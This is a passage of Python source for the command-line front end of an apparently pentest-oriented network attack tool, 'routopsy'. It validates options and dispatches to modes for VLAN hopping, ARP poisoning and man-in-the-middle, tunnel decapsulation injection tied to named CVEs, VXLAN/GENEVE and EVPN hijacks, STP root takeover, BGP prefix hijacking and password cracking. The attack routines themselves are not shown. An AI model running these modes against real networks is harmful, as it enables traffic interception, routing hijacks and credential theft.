    parser.add_argument('--vlan-hop', required=False, action='store_true', help='L2 attack (self-contained): 802.1Q double-tag VLAN hop. Inject a frame tagged outer=--vlan-native (the trunk native VLAN, popped by the first switch) + inner=--vlan-target into a VLAN you cannot reach. One-way. Needs --interface and --vlan-target; an ICMP probe (--vlan-target-ip) or a gratuitous ARP (--vlan-arp-mac).')
    parser.add_argument('--vlan-native', required=False, type=int, metavar='ID', help='Outer 802.1Q tag for --vlan-hop = the trunk native VLAN (default 1). The first switch pops this.')
    parser.add_argument('--vlan-target', required=False, type=int, metavar='ID', help='Inner 802.1Q tag for --vlan-hop = the VLAN to reach on the far switch.')
    parser.add_argument('--vlan-target-ip', required=False, metavar='IP', help='Destination IP (in the target VLAN) for the ICMP probe, or the victim for the gratuitous ARP.')
    parser.add_argument('--vlan-src-ip', required=False, metavar='IP', help='Source IP for the injected payload (use one in the target VLAN subnet). Defaults to the interface IP.')
    parser.add_argument('--vlan-arp-mac', required=False, metavar='MAC', help='Inject a gratuitous ARP (claim --vlan-src-ip is-at this MAC) into the target VLAN instead of an ICMP probe — cross-VLAN ARP poisoning.')
    parser.add_argument('--vlan-count', required=False, type=int, metavar='N', help='How many double-tagged frames to send for --vlan-hop (default 5).')

    args = parser.parse_args()

    # --vxlan-scan is a self-contained recon mode: it drives raw probes on an
    # interface and needs none of the scan/attack machinery. Handle and exit.
    if args.vxlan_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --vxlan-scan.')
            sys.exit(1)
        if args.vxlan_port:
            try:
                ports = [int(p) for p in str(args.vxlan_port).split(',') if p.strip()]
            except ValueError:
                print('--vxlan-port must be comma-separated port numbers.')
                sys.exit(1)
        else:
            from routopsy.protocols import vxlan as _vxlan
            ports = [_vxlan.VXLAN_DEFAULT_PORT, _vxlan.VXLAN_LINUX_PORT]
        run_vxlan_scan(args.interface, args.vxlan_scan, args.vxlan_overlay,
                       args.vxlan_vni, ports,
                       float(args.scan_timeout) if args.scan_timeout else 2.0)
        sys.exit(0)

    # --gre-scan is a self-contained recon mode: probe a GRE endpoint and report
    # whether it decapsulates unvalidated GRE (CVE-2024-7595). Handle and exit.
    if args.gre_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --gre-scan.')
            sys.exit(1)
        gre_keys = None
        if args.gre_key:
            try:
                gre_keys = [int(k, 0) for k in str(args.gre_key).split(',') if k.strip()]
            except ValueError:
                print('--gre-key must be comma-separated integers (32-bit).')
                sys.exit(1)
        run_gre_scan(args.interface, args.gre_scan, args.gre_overlay,
                     args.gre_inner_target, args.gre_inner_src, gre_keys,
                     float(args.scan_timeout) if args.scan_timeout else 2.0,
                     outer_src=args.gre_outer_src)
        sys.exit(0)

    # --gre-inject is the Phase 2 companion: inject an inner packet into the
    # network behind a GRE endpoint. Handle and exit.
    if args.gre_inject:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --gre-inject.')
            sys.exit(1)
        gre_key = None
        if args.gre_key:
            try:
                gre_key = int(str(args.gre_key).split(',')[0], 0)
            except ValueError:
                print('--gre-key must be an integer (32-bit).')
                sys.exit(1)
        run_gre_inject(args.interface, args.gre_inject, args.gre_inner_target,
                       args.gre_inner_src, args.gre_spoof_src, gre_key,
                       args.gre_count, args.gre_listen,
                       outer_src=args.gre_outer_src)
        sys.exit(0)

    # --gre-connect is the Phase 3 kernel-GRE plumbing: create/remove a kernel
    # GRE netdev so the normal engine can peer BGP over the decap. Handle+exit.
    if args.gre_connect:
        if not args.gre_disconnect:
            if not args.interface or not utility.check_if_interface_exists(args.interface):
                print('Please provide a valid --interface (underlay device) for --gre-connect.')
                sys.exit(1)
        gre_ckey = None
        if args.gre_key:
            try:
                gre_ckey = int(str(args.gre_key).split(',')[0], 0)
            except ValueError:
                print('--gre-key must be an integer (32-bit).')
                sys.exit(1)
        run_gre_connect(args.interface, args.gre_connect, args.gre_local_ip,
                        args.gre_route, gre_ckey, args.gre_disconnect)
        sys.exit(0)

    # --ipip-scan is a self-contained recon mode: probe an IP-in-IP endpoint and
    # report whether it decapsulates unvalidated IP-in-IP (CVE-2020-10136).
    if args.ipip_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --ipip-scan.')
            sys.exit(1)
        run_ipip_scan(args.interface, args.ipip_scan, args.ipip_overlay,
                      args.ipip_inner_target, args.ipip_inner_src,
                      float(args.scan_timeout) if args.scan_timeout else 2.0,
                      outer_src=args.ipip_outer_src)
        sys.exit(0)

    # --ipip-inject is the Phase 2 companion: inject an inner packet into the
    # network behind an IP-in-IP endpoint. Handle and exit.
    if args.ipip_inject:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --ipip-inject.')
            sys.exit(1)
        run_ipip_inject(args.interface, args.ipip_inject, args.ipip_inner_target,
                        args.ipip_inner_src, args.ipip_spoof_src,
                        args.ipip_count, args.ipip_listen,
                        outer_src=args.ipip_outer_src)
        sys.exit(0)

    # --ipip-connect is the Phase 3 kernel-IP-in-IP plumbing: create/remove a
    # kernel ipip netdev so the normal engine can peer BGP over the decap.
    if args.ipip_connect:
        if not args.ipip_disconnect:
            if not args.interface or not utility.check_if_interface_exists(args.interface):
                print('Please provide a valid --interface (underlay device) for --ipip-connect.')
                sys.exit(1)
        run_ipip_connect(args.interface, args.ipip_connect, args.ipip_local_ip,
                         args.ipip_route, args.ipip_disconnect)
        sys.exit(0)

    # --sit-scan is a self-contained recon mode: probe a 6in4 endpoint and report
    # whether it decapsulates unvalidated proto-41 inward (CVE-2025-23018).
    if args.sit_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --sit-scan.')
            sys.exit(1)
        run_sit_scan(args.interface, args.sit_scan, args.sit_overlay,
                     args.sit_inner_target, args.sit_inner_src,
                     float(args.scan_timeout) if args.scan_timeout else 2.0,
                     outer_src=args.sit_outer_src)
        sys.exit(0)

    # --sit-inject is the 6in4 companion: inject an inner IPv6 packet into the
    # network behind a 6in4 endpoint. Handle and exit.
    if args.sit_inject:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --sit-inject.')
            sys.exit(1)
        run_sit_inject(args.interface, args.sit_inject, args.sit_inner_target,
                       args.sit_inner_src, args.sit_spoof_src,
                       args.sit_count, args.sit_listen,
                       outer_src=args.sit_outer_src)
        sys.exit(0)

    # --sit-connect is the 6in4 kernel-tunnel plumbing: create/remove a kernel
    # sit netdev so the normal engine can peer IPv6 BGP over the decap.
    if args.sit_connect:
        if not args.sit_disconnect:
            if not args.interface or not utility.check_if_interface_exists(args.interface):
                print('Please provide a valid --interface (underlay device) for --sit-connect.')
                sys.exit(1)
        run_sit_connect(args.interface, args.sit_connect, args.sit_local_ip,
                        args.sit_route, args.sit_disconnect)
        sys.exit(0)

    # --vxlan-inject is the Phase 2 companion: a self-contained overlay
    # injection / FDB-poison mode. Handle and exit.
    if args.vxlan_inject:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --vxlan-inject.')
            sys.exit(1)
        if args.vxlan_port:
            try:
                inject_port = int(str(args.vxlan_port).split(',')[0])
            except ValueError:
                print('--vxlan-port must be a port number.')
                sys.exit(1)
        else:
            from routopsy.protocols import vxlan as _vxlan
            inject_port = _vxlan.VXLAN_DEFAULT_PORT
        run_vxlan_inject(args.interface, args.vxlan_inject, args.vxlan_vni,
                         args.vxlan_overlay, inject_port, args.vxlan_reach,
                         args.vxlan_poison, args.vxlan_listen,
                         float(args.scan_timeout) if args.scan_timeout else 2.0)
        sys.exit(0)

    # --vxlan-connect is the Phase 3 kernel-VTEP plumbing: create/remove a kernel
    # VXLAN netdev so the normal engine can route over the overlay. Handle+exit.
    if args.vxlan_connect:
        # Teardown only needs the VNI (to derive the name); bring-up needs a dev.
        if not args.vxlan_disconnect:
            if not args.interface or not utility.check_if_interface_exists(args.interface):
                print('Please provide a valid --interface (underlay device) for --vxlan-connect.')
                sys.exit(1)
        if args.vxlan_port:
            try:
                connect_port = int(str(args.vxlan_port).split(',')[0])
            except ValueError:
                print('--vxlan-port must be a port number.')
                sys.exit(1)
        else:
            from routopsy.protocols import vxlan as _vxlan
            connect_port = _vxlan.VXLAN_DEFAULT_PORT
        run_vxlan_connect(args.interface, args.vxlan_connect, args.vxlan_vni,
                          connect_port, args.vxlan_local_ip, args.vxlan_disconnect)
        sys.exit(0)

    # --geneve-scan is a self-contained recon mode: sweep a GENEVE endpoint's
    # VNIs (udp/6081) and report which it decapsulates. Handle and exit.
    if args.geneve_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --geneve-scan.')
            sys.exit(1)
        if args.geneve_port:
            try:
                g_ports = [int(p) for p in str(args.geneve_port).split(',') if p.strip()]
            except ValueError:
                print('--geneve-port must be comma-separated port numbers.')
                sys.exit(1)
        else:
            from routopsy.protocols import geneve as _geneve
            g_ports = [_geneve.GENEVE_DEFAULT_PORT]
        run_geneve_scan(args.interface, args.geneve_scan, args.geneve_overlay,
                        args.geneve_vni, g_ports,
                        float(args.scan_timeout) if args.scan_timeout else 2.0)
        sys.exit(0)

    # --geneve-inject is the Phase 2 companion: a self-contained overlay
    # injection / FDB-poison mode. Handle and exit.
    if args.geneve_inject:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --geneve-inject.')
            sys.exit(1)
        if args.geneve_port:
            try:
                g_inject_port = int(str(args.geneve_port).split(',')[0])
            except ValueError:
                print('--geneve-port must be a port number.')
                sys.exit(1)
        else:
            from routopsy.protocols import geneve as _geneve
            g_inject_port = _geneve.GENEVE_DEFAULT_PORT
        run_geneve_inject(args.interface, args.geneve_inject, args.geneve_vni,
                          args.geneve_overlay, g_inject_port, args.geneve_reach,
                          args.geneve_poison, args.geneve_listen,
                          float(args.scan_timeout) if args.scan_timeout else 2.0)
        sys.exit(0)

    # --geneve-connect is the Phase 3 kernel-netdev plumbing: create/remove a
    # kernel GENEVE netdev so the normal engine can route over the overlay.
    if args.geneve_connect:
        if args.geneve_port:
            try:
                g_connect_port = int(str(args.geneve_port).split(',')[0])
            except ValueError:
                print('--geneve-port must be a port number.')
                sys.exit(1)
        else:
            from routopsy.protocols import geneve as _geneve
            g_connect_port = _geneve.GENEVE_DEFAULT_PORT
        run_geneve_connect(args.interface, args.geneve_connect, args.geneve_vni,
                           g_connect_port, args.geneve_local_ip, args.geneve_disconnect)
        sys.exit(0)

    # --evpn-scan is self-contained BGP EVPN recon over TCP/179 (no --interface
    # needed; it peers an L3 address). Handle and exit.
    if args.evpn_scan:
        if not args.evpn_asn:
            print('--evpn-scan needs --evpn-asn (the AS to present; match the fabric AS for iBGP).')
            sys.exit(1)
        run_evpn_scan(args.evpn_scan, args.evpn_asn, args.evpn_local_ip,
                      args.evpn_router_id,
                      float(args.scan_timeout) if args.scan_timeout else 20.0)
        sys.exit(0)

    # --evpn-hijack originates a Type-2 MAC route over the same self-contained
    # BGP EVPN session (no --interface; it peers an L3 address). Handle and exit.
    if args.evpn_hijack:
        missing = [n for n, v in (('--evpn-asn', args.evpn_asn),
                                  ('--evpn-victim-mac', args.evpn_victim_mac),
                                  ('--evpn-vtep', args.evpn_vtep),
                                  ('--evpn-vni', args.evpn_vni)) if not v]
        if missing:
            print('--evpn-hijack needs {} (and --evpn-asn must match the fabric '
                  'AS for iBGP).'.format(', '.join(missing)))
            sys.exit(1)
        run_evpn_hijack(args.evpn_hijack, args.evpn_asn, args.evpn_local_ip,
                        args.evpn_victim_mac, args.evpn_vtep, args.evpn_vni,
                        args.evpn_victim_ip, args.evpn_router_id, args.evpn_rd,
                        args.evpn_mobility_seq, args.evpn_sticky,
                        not args.evpn_no_vtep_announce,
                        float(args.evpn_hold_time) if args.evpn_hold_time else 60.0)
        sys.exit(0)

    # --lldp-scan is a self-contained passive L2 recon mode: listen for LLDP
    # announcements on an interface and report neighbours. Handle and exit.
    if args.lldp_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --lldp-scan.')
            sys.exit(1)
        run_lldp_scan(args.interface,
                      float(args.scan_timeout) if args.scan_timeout else 35.0)
        sys.exit(0)

    # --stp-scan is passive L2 recon: observe the spanning tree. Handle+exit.
    if args.stp_scan:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --stp-scan.')
            sys.exit(1)
        run_stp_scan(args.interface,
                     float(args.scan_timeout) if args.scan_timeout else 10.0)
        sys.exit(0)

    # --stp-takeover is the flagship L2 attack: claim the root bridge. Handle+exit.
    if args.stp_takeover:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --stp-takeover.')
            sys.exit(1)
        priority = args.stp_priority if args.stp_priority is not None else 0
        if priority < 0 or priority > 0xFFFF:
            print('--stp-priority must be 0-65535.')
            sys.exit(1)
        run_stp_takeover(args.interface, priority,
                         float(args.scan_timeout) if args.scan_timeout else 30.0,
                         bool(args.stp_rstp))
        sys.exit(0)

    # --arp-mitm is a self-contained L2 on-path attack that feeds the same
    # visibility report as the L3 attacks. Handle and exit.
    if args.arp_mitm:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --arp-mitm.')
            sys.exit(1)
        if not args.arp_victim:
            print('Please provide --arp-victim for --arp-mitm.')
            sys.exit(1)
        run_arp_mitm(args.interface, args.arp_victim, args.arp_gateway,
                     float(args.scan_timeout) if args.scan_timeout else 30.0,
                     args.report)
        sys.exit(0)

    # --vlan-hop is a self-contained L2 double-tagging injection. Handle and exit.
    if args.vlan_hop:
        if not args.interface or not utility.check_if_interface_exists(args.interface):
            print('Please provide a valid --interface for --vlan-hop.')
            sys.exit(1)
        if args.vlan_target is None:
            print('Please provide --vlan-target (the inner/destination VLAN) for --vlan-hop.')
            sys.exit(1)
        run_vlan_hop(args.interface,
                     args.vlan_native if args.vlan_native is not None else 1,
                     args.vlan_target, args.vlan_target_ip, args.vlan_src_ip,
                     args.vlan_arp_mac, args.vlan_count if args.vlan_count else 5)
        sys.exit(0)

    # --crack is a self-contained mode: it does not need the scan/attack
    # machinery, a target, or (when reading a pcap) an interface. Handle it
    # first and exit.
    if args.crack:
        if not args.wordlist and not args.john:
            print('Provide a --wordlist to crack, and/or --john <file> to export hashes.')
            sys.exit(1)
        if args.wordlist and not os.path.isfile(args.wordlist):
            print('Please provide a valid --wordlist for --crack.')
            sys.exit(1)
        if not args.pcap and not args.interface:
            print('For --crack, provide --pcap <file> or --interface <iface> to capture from.')
            sys.exit(1)
        if args.pcap and not os.path.isfile(args.pcap):
            print('The --pcap file provided does not exist.')
            sys.exit(1)
        if not args.pcap and not utility.check_if_interface_exists(args.interface):
            print('The interface provided does not exist')
            sys.exit(1)
        run_crack(args.interface, args.pcap, args.wordlist,
                  int(args.count) if args.count else 0, args.scan_timeout,
                  john_out=args.john)
        sys.exit(0)

    validate = True
    inject_ip_addresses = []
    protocols = []
    redirect_ip_addresses = []
    redirect_local_ip_addresses = []
    inject_local_ip_addresses = []

    if args.inject or args.redirect or args.redirect_local or args.inject_local or args.hijack:
        args.scan = True
        args.attack = True

    if not (args.scan or args.attack):
        validate = False
        print("Please provide an action to perform using the --scan or --attack flags.")

    if not args.interface or not utility.check_if_interface_exists(args.interface):
        print('Please provide a valid --interface for scan/attack.')
        validate = False
    
    if args.attack and not args.target:
        print('Please provide a target when performing an attack.')
        validate = False

    if args.attack:
        args.scan = True

    inject_ips = False
    inject_local_ips = False
    redirect_ips = False
    redirect_local_ips = False

    if args.inject:
        inject_ips = True
        valid_ips = True

        for ip in args.inject[0]:
            if not utility.check_if_valid_ipaddress_with_cidr(ip):
                valid_ips = False
            else:
                inject_ip_addresses.append(ip)

        if not valid_ips:
            validate = False
            print('IP addresses to be injected should be valid and in CIDR notation, eg. 10.20.30.3/24')

    if args.hijack:
        inject_ips = True
        valid_ips = True

        for target in args.hijack[0]:
            if not utility.check_if_valid_ipaddress_with_cidr(target):
                valid_ips = False
                continue

            more_specifics = bgp.compute_hijack_prefixes(target)
            if bgp.is_host_route(target):
                print('[hijack]{} is a host route; advertising the equal prefix {} '
                      '(relies on BGP best-path, not longest-prefix-match).'.format(target, more_specifics[0]))
            else:
                print('[hijack]{} -> injecting more-specifics {} '
                      '(longest-prefix-match always wins).'.format(target, ', '.join(more_specifics)))

            for prefix in more_specifics:
                inject_ip_addresses.append(prefix)

        if not valid_ips:
            validate = False
            print('Hijack targets should be valid and in CIDR notation, eg. 203.0.113.0/24 or 192.0.2.1/32')

    if args.redirect:
        redirect_ips = True
        valid_ips = True

        for ip in args.redirect[0]:
            if not utility.check_if_valid_ipaddress_with_cidr(ip):
                valid_ips = False
            else:
                redirect_ip_addresses.append(ip)

        if not valid_ips:
            validate = False
            print('IP addresses to PitM should be valid and in CIDR notation, eg. 10.20.30.3/24')

    if args.redirect_local:
        redirect_local_ips = True
        valid_ips = True

        for ip in args.redirect_local[0]:
            if not utility.check_if_valid_ipaddress_with_cidr(ip):
                valid_ips = False
            else:
                redirect_local_ip_addresses.append(ip)

        if not valid_ips:
            validate = False
            print('IP addresses to PitM should be valid and in CIDR notation, eg. 10.20.30.3/24')

    if args.inject_local:
        inject_local_ips = True
        valid_ips = True

        for ip in args.inject_local[0]:
            if not utility.check_if_valid_ipaddress_with_cidr(ip):
                valid_ips = False
            else:
                inject_local_ip_addresses.append(ip)

        if not valid_ips:
            validate = False
            print('IP addresses to PitM should be valid and in CIDR notation, eg. 10.20.30.3/24')

    if not args.protocol:
        protocols = utility.protocols
    else:
        for protocol in args.protocol:
            protocols.append(protocol)

    # Effective scan packet count: an explicit --count always wins; otherwise
    # capture without a count limit (0) when --scan-timeout bounds the window,
    # else fall back to the historical default of 1 packet.
    if args.count is not None:
        scan_count = int(args.count)
    elif args.scan_timeout is not None:
        scan_count = 0
    else:
        scan_count = 1

    if validate:
        user_var.set_data(args.interface, scan_count, inject_ips, inject_ip_addresses, args.scan, args.attack, protocols, args.path, args.target, redirect_ips, redirect_ip_addresses, args.clean, int(args.attack_count), inject_local_ips, inject_local_ip_addresses, redirect_local_ips, redirect_local_ip_addresses, args.password)
        user_var.scan_timeout = args.scan_timeout
        user_var.asn = args.asn
        user_var.report = args.report
        main()


if __name__ == "__main__":
    cli()

